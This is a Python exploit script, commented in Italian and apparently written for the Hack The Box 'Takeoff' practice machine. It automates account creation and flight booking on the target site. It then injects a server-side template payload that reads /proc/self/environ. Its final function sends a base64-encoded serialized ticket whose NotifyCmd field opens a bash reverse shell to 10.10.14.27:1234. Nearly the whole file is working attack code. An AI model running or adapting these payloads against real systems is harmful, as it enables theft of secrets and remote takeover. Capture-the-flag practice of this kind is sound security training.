import requests
import argparse
import json
from utils import badges

def AcquisisciArgomenti():
    parser=argparse.ArgumentParser(description="Exploit per la macchina Takeoff HTB")

    parser.add_argument("-u","--url",required=True,type=str,help="URL del target")
    parser.add_argument("-e","--endpoint",type=str,default="/",help="endpoint del target")
    parser.add_argument("-x","--method",type=str,default="GET",help="metodo HTTP")
    parser.add_argument("--json",action="store_true",help="flag per formattare la risposta json")
    parser.add_argument("--create",action="store_true",help="flag per creare un account nel sito")
    parser.add_argument("--book",action="store_true",help="flag per creare ka prenotazione con la nota SSTI")
    parser.add_argument("--exploit",action="store_true",help="flag per attivare l'exploit")

    argomenti=parser.parse_args()
    return argomenti

def FormattaRispostaJson(richiesta):
    try:
        richiesta_json=richiesta.json()
        richiesta_formattata=json.dumps(richiesta_json,indent=4,ensure_ascii=True)
        return richiesta_formattata
    except:
        return None

def Login(url):
    dati_login={
        "email":"alexshadow@takeoff.htb",
        "password":"password"
    }
    login=f"{url}/sign-in"
    sessione=requests.Session()
    sessione.post(url=login,data=dati_login,timeout=5)
    return sessione
    
# funzione che crea l'account e aggiunge la carta di pagamento
def CreaAccount(url):
    creazione_account=f"{url}/sign-up"
    aggiunta_carta=f"{url}/payment-cards"
    # sessione per tenere traccia dei cookie
    dati_registrazione={
        "name":"Alessandro",
        "email":"alexshadow@takeoff.htb",
        "password":"password"
    }
    requests.post(url=creazione_account,data=dati_registrazione,timeout=5)

    sessione=Login(url)

    dati_carta={
        "pan":"1234567891234567",
        "cardholder_name":"Alex Shadow",
        "exp_month":"6",
        "exp_year":"2027"
    }
    sessione.post(url=aggiunta_carta,data=dati_carta,timeout=5)

# funzione che sfrutta la SSTI
def AggiungiNotaSSTI(url,sessione,pnr):
    nota=f"{url}/tickets/{pnr}/notes"

    # ipotizzato ---> il file è del kernel linux
    payload='{{ .File "/proc/self/environ" }}'
    
    note={
        "notes": payload
    }
    sessione.post(url=nota,data=note,timeout=5)

def CreaPrenotazione(url):
    sessione = Login(url)
    
    # 1. Inizializziamo il volo
    dati_posto = {
        "schedule_id": "11329",
        "seat_ids": "81"
    }
    posto = f"{url}/book/start"
    
    #requests segue il redirect, quindi 'risposta_posto.url' conterrà il nuovo indirizzo!
    risposta_posto = sessione.post(url=posto, data=dati_posto, timeout=5)
    
    # Estraiamo il nuovo PNR direttamente dall'URL in cui siamo atterrati
    try:
        url_parti = risposta_posto.url.split('/')
        # Il PNR si trova di solito dopo la parola 'book'
        indice_book = url_parti.index('book')
        nuovo_pnr = url_parti[indice_book + 1]
        badges.successo(f"Catturato nuovo PNR dinamico: {nuovo_pnr}")
    
    except Exception as e:
        badges.errore(f"Impossibile recuperare il PNR dall'URL: {risposta_posto.url}")
        return

    # 2. Inseriamo i dati del passeggero usando il PNR dinamico
    dati_passeggero = {
        "full_name": "Alex Shadow",
        "dob": "2004-06-05",
        "id_type": "passport",
        "id_number": "1234"
    }
    passeggero = f"{url}/book/{nuovo_pnr}/passengers"
    sessione.post(url=passeggero, data=dati_passeggero, timeout=5)

    # 3. Inviamo il pagamento
    dati_pagamento = {
        "payment_card_id": "1"
    }
    pagamento = f"{url}/book/{nuovo_pnr}/payment"
    
    # Catturiamo l'output finale dell'exploit
    risposta=sessione.post(url=pagamento, data=dati_pagamento, timeout=5)
    # attiva la funzione che aggiunge la nota per la SSTI
    AggiungiNotaSSTI(url=url,sessione=sessione,pnr=nuovo_pnr)
    return risposta

# POST a /api/check-in con il QR code

# funzione per l'exploit tramite la prenotazione del volo ---> qr code
def Exploit(url):
    sessione=Login(url=url)
    target=f"{url}/api/check-in"
    # payload da cambiare
    payload="ThAAHSpnb2IuVmVyaWZ5VGlja2V0QXV0aGVudGljaXR5fwMBARhWZXJpZnlUaWNrZXRBdXRoZW50aWNpdHkB/4AAAQEBBERhdGEBCgAAAP+//4D/uwH/t3siUE5SIjoiTkRGMkRaIiwiVG9rZW4iOiI1Zjc1ZGZhZGQwNmFhZmI2NDdjMDE0NmI2ZmZiNjUzNyIsIlNlYXQiOiIxQSIsIlBhc3NlbmdlciI6IkFsZXggU2hhZG93IiwiTm90aWZ5Q21kIjoiYmFzaCAtYyAnYmFzaCAtaSBcdTAwM2VcdTAwMjYgL2Rldi90Y3AvMTAuMTAuMTQuMjcvMTIzNCAwXHUwMDNlXHUwMDI2MScifQD4ctsqfOvkBTLl2Q22bSD+lL5ZJ3Xi7l8AYniEy5/K2Q=="
    parametri_qr={
        "qr_data":payload,
        "gate":"WEB"
    }
    
    risposta_finale=sessione.post(target,data=parametri_qr,timeout=10)
    return risposta_finale

def main():
    argomenti=AcquisisciArgomenti()

    url=argomenti.url
    endpoint=argomenti.endpoint
    metodo=argomenti.method.upper()
    formatta_json=argomenti.json
    crea_account=argomenti.create
    exploit=argomenti.exploit
    book=argomenti.book

    target=f"{url}{endpoint}"

    try:
        badges.informazione("creazione della richiesta...")
        # se EXPLOIT e CREATE sono entrambi True blocca l'esecuzione
        if crea_account==True and exploit==True and book==True:
            badges.errore("i flag CREATE,BOOK ed EXPLOIT non possono essere attivati allo stesso tempo")
            return
        
        if crea_account==True:
            badges.avvertimento("ATTENZIONE! il flag CREATE è attivo, l'endpoint è fissato nella funzione")
            CreaAccount(url=url)
            badges.successo("account creato")

        elif book==True:
            badges.avvertimento("ATTENZIONE! il flag BOOK è attivo, l'endpoint è fissato nella funzione")
            risposta=CreaPrenotazione(url=url)
            if "Confirmed" in risposta.text:
                badges.successo("prenotazione effettuata")
            else:
                badges.errore("errore nella prenotazione")

        elif exploit==True:
            badges.avvertimento("ATTENZIONE! il flag EXPLOIT è attivo, l'endpoint è fissato nella funzione")
            risposta=Exploit(url=url)
        else:
            richiesta=requests.request(method=metodo,url=target,timeout=5)
            if richiesta.status_code>=200 and richiesta.status_code<=299:
                badges.successo("richiesta accettata correttamente")
            else:
                badges.errore("errore nella richiesta")
            
            badges.informazione(f"{metodo} verso {target}")
            badges.informazione(f"codice risposta: {richiesta.status_code}")

            if formatta_json==True:
                richiesta_formattata=FormattaRispostaJson(richiesta)
                if richiesta_formattata is None:
                    badges.errore(f"errore nella formattazione JSON")
                else:
                    print(richiesta_formattata)
            else:
                print(richiesta.text)

    except Exception as e:
        badges.errore(f"ERRORE EXPLOIT: {e}")

if __name__=="__main__":
    main()